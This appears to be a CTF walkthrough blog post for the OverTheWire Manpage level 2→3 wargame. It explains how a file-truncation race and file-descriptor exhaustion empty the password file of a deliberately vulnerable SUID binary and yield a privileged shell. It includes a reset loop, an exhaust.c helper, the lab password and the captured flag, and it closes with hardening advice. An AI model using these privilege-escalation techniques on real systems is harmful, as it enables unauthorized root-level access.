---
title: "OverTheWire Manpage — Level 2 → 3"
description: "A step by step tutorial for OverTheWire Manpage Level 2 → 3."
pubDate: "2025-06-06"
slug: "overTheWire-Manpage-Level-2-to-3"
category: "Pwn"
series: "manpage"
seriesOrder: 3
difficulty: "Advanced"
tags: ["overthewire", "pwn", "linux", "elf-internals", "suid", "ssh"]
officialUrl: "https://overthewire.org/wargames/manpage/manpage3.html"
comments: true
readingTime: 5
---

## Login

Use the **manpage2** account from the previous level:

```bash
ssh manpage2@manpage.labs.overthewire.org -p 2224
# password: ailaifeipu
```

---

## Goal

We are given two binaries: **`/manpage/manpage3`** and **`/manpage/manpage3-reset`**.
The program compares our input against the contents of `/manpage/manpage3_password`.
On disk, `/manpage/manpage3` is an SUID-privileged executable owned by `manpage3`. Whenever it runs, it opens `/manpage/manpage3_password`, reads up to 256 bytes into a stack buffer, reads a line from `stdin`, and compares the two buffers with `strcmp`. Normally `/manpage/manpage3_password` holds 256 random bytes from `/dev/urandom`—impossible to guess and awkward to type through `fgets` (which stops at newlines and caps at `255` characters plus a `'\0'` terminator).

Our goal is not to guess the random secret, but to force `/manpage/manpage3_password` into an **empty (0-byte) state** when `manpage3` opens and reads it, so that sending an empty string (`EOF`) makes `strcmp("", "")` succeed and drops us into an elevated shell.

---

## Given programs

**manpage3**

```c
#define PASS_PATH "/manpage/manpage3_password"

int main() {
    int rfd = open(PASS_PATH, O_RDONLY);
    char buf[256];
    char buf2[256];
    memset(buf, '\0', sizeof buf);
    memset(buf2, '\0', sizeof buf2);
    read(rfd, buf2, sizeof buf);
    fgets(buf, sizeof buf, stdin);

    if(!strcmp(buf, buf2)) {
        printf("Wow, you should play the lottery!\\n");
        setuid(geteuid());
        system("/bin/sh");
    }
    return 0;
}
```

**manpage3-reset**

```c
#define PASS_PATH "/manpage/manpage3_password"

int main() {
    FILE *wf;
    FILE *rf;
    wf = fopen(PASS_PATH,"w");
    rf = fopen("/dev/urandom","r");
    char buf[256];

    fread(buf, 1, sizeof buf, rf);
    fwrite(buf, 1, sizeof buf, wf);
    return 0;
}
```

---

## Approach

We need to make `/manpage/manpage3_password` temporarily empty so that `strcmp("", "") == 0`.

Two possible strategies:

1. **Race condition:**
   Continuously reset the password file with `manpage3-reset` and, at the right moment, run `manpage3` while the file is in a wiped state (before random bytes are written).

2. **File descriptor exhaustion:**
   If `manpage3-reset` fails to open `/dev/urandom` (too many files already open), it writes nothing, leaving an empty password file.

---

## Under the Hood: VFS Truncation, stdio Buffering, and FD Limits

Understanding why both attacks work requires tracing how glibc `FILE *` streams map onto Linux syscalls and kernel descriptor tables.

### 1. Immediate VFS truncation vs. buffered user-space writes

In `manpage3-reset`, `fopen(PASS_PATH, "w")` issues `openat(2)` with `O_WRONLY | O_CREAT | O_TRUNC`. Inside the Linux VFS, `O_TRUNC` sets the inode size to `0` bytes **immediately during `openat`**, before `manpage3-reset` reads `/dev/urandom`.

Meanwhile, `wf` is a buffered `FILE *` stream (`stdio`), not a raw FD. `fwrite(buf, 1, sizeof buf, wf)` copies those 256 bytes into a user-space buffer inside `wf` rather than calling `write(2)` right away; the actual `write(2)` typically waits until process teardown flushes open streams (`exit()`). That creates a wide TOCTOU (Time-of-Check to Time-of-Use) window:

```text
manpage3-reset (PID A)                    manpage3 (PID B)
──────────────────────                    ────────────────
openat(PASS_PATH, O_WRONLY|O_TRUNC)
  └─> Kernel VFS truncates file to 0 B
fopen("/dev/urandom", "r")                open(PASS_PATH, O_RDONLY)
fread(buf, 1, 256, rf)                    read(rfd, buf2, 256) ──> returns 0!
fwrite(buf, 1, 256, wf)  [buffered]       fgets(buf, 256, stdin) [EOF -> ""]
exit() -> flushes write(256 bytes)        strcmp("", "") == 0 ──> /bin/sh!
```

On the victim side, `manpage3` makes three broken assumptions:
* It ignores whether `open()` returned `-1` or `read()` returned `256` bytes; on a 0-byte file, `read()` returns `0` and leaves `buf2` full of `'\0'` bytes from `memset`.
* `fgets(buf, sizeof buf, stdin)` returns `NULL` on immediate `EOF` without touching `buf`, keeping `buf` all `'\0'` bytes.
* Calling `setuid(geteuid())` before `system("/bin/sh")` preserves the `manpage3` effective UID instead of letting `/bin/sh` drop SUID privileges.

### 2. Per-process FD tables and `execve` inheritance

Every Linux process owns a file descriptor table (`struct files_struct` in the kernel) capped by the `RLIMIT_NOFILE` resource limit—commonly `1024` for the soft limit. Unless a descriptor is opened with `O_CLOEXEC` (or `"e"` in `fopen`), **open file descriptors survive `execve(2)`**.

In `exhaust.c`, the process starts with 3 open descriptors (`0` stdin, `1` stdout, `2` stderr) and opens `1020` more files (`3` through `1022`), leaving **only 1 free slot** (`1023`) before calling `execve("/manpage/manpage3-reset", ...)`:

```text
FD Table at execve() into manpage3-reset (RLIMIT_NOFILE = 1024)
[0: stdin] [1: stdout] [2: stderr] [3..1022: 1020 leaked FDs] [1023: FREE]
                                                                  │
  1. fopen(PASS_PATH, "w")     ──> grabs FD 1023 (truncates file to 0 B!)
  2. fopen("/dev/urandom","r") ──> needs FD 1024 -> fails (-EMFILE), returns NULL
  3. fread(..., NULL)          ──> NULL stream dereference crashes before flush
```

Because `wf` is opened *before* `rf`, `manpage3-reset` succeeds in truncating `/manpage/manpage3_password` using the final available slot (`1023`), then fails with `EMFILE` ("Too many open files") on `/dev/urandom`. Passing `NULL` to `fread` crashes the process before `wf` ever flushes, deterministically freezing the password file at 0 bytes with zero race needed.

---

## Solution 1: Race Condition

Run an infinite loop to reset quickly:

```bash
while true; do
    /manpage/manpage3-reset
done
```

Then in another terminal, run:

```bash
/manpage/manpage3
```

Provide **Ctrl-D** (EOF = empty string) as input.
After a few tries (2–4 usually), you’ll hit the window where the password file is empty and drop into a shell.

---

## Solution 2: File Descriptor Exhaustion

Write a small C helper that opens many files until the process hits the limit, then execs `manpage3-reset`:

```c
// exhaust.c
#include <unistd.h>
#include <stdio.h>

int main() {
    FILE *f;
    for (int i = 0; i < 1020; ++i) {
        f = fopen("/manpage/manpage3", "r");
    }
    char* argv[] = { "/manpage/manpage3-reset", NULL };
    char* envp[] = { NULL };
    execve("/manpage/manpage3-reset", argv, envp);
}
```

Compile and run:

```bash
cc -o exhaust exhaust.c
./exhaust
```

Now the reset fails to open `/dev/urandom`, so it writes nothing to the password file.
Next run:

```bash
/manpage/manpage3
```

Press **Ctrl-D** → empty string matches → shell spawned.

---

## Flag

Inside the shell you can read the flag. In my run it was:

```
iaceigicie
```

---

## Why this works

* `manpage3-reset` truncates the password file first, then writes random data.
* Race condition: If we catch it right after truncate and before write, the password file is empty.
* FD exhaustion: Prevents opening `/dev/urandom`, so nothing is written → empty password.
* `strcmp("", "")` passes, granting us a privileged shell.

---

## Troubleshooting

* **Timing off (race method):** Keep looping; success is probabilistic.
* **FD exhaustion not working:** Check `ulimit -n` (default \~1024). Adjust loop count accordingly.
* **Empty input issue:** Use **Ctrl-D** to send EOF (not an actual space or newline). Piping `< /dev/null` also triggers immediate `EOF`, though `/bin/sh` will exit right away unless you keep `stdin` open (e.g., `(cat) | /manpage/manpage3`).
* **Inspecting syscalls with `strace`:** Tracing a local non-SUID build via `strace -e trace=open,openat,read,write,close ./manpage3-reset` (remember `strace`/`ptrace` ignores SUID elevation on privileged binaries) shows `O_TRUNC` firing before `/dev/urandom` is opened and confirms `write(..., 256)` is buffered until exit.
* **Checking ELF mitigations:** Running `readelf -s /manpage/manpage3` or `checksec --file=/manpage/manpage3` confirms this is a pure OS/logic vulnerability—modern memory mitigations (ASLR, NX, PIE, stack canaries, RELRO) do not stop file races or descriptor exhaustion.

---

## Hardening Note: Atomic Replacement and Safe Error Handling

This bug class disappears when file updates are written atomically and system calls are checked rigorously:

1. **Write-then-rename (`mkstemp` + `rename`):** Never truncate a live secret file with `fopen(..., "w")`. Write and `fsync` the 256 bytes into a `0600` temp file in the same directory, verify all `256` bytes were read from `/dev/urandom` (or `getrandom(2)`), then swap atomically with `rename(2)` so readers never observe a 0-byte state.
2. **Check every return value:** Reject `rf == NULL`, short `fread` counts, `rfd < 0`, `read(...) != sizeof(buf2)`, and `fgets(...) == NULL`.
3. **Avoid fragile SUID helpers:** Callers control `ulimit`, `envp`, and inherited FDs across `execve`; modern Linux replaces SUID helpers with isolated `systemd` services or Unix-socket daemons running with clean descriptor tables.

---

**Congrats 🎉** You’re now through **Level 2 → 3** — classic race condition fun!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

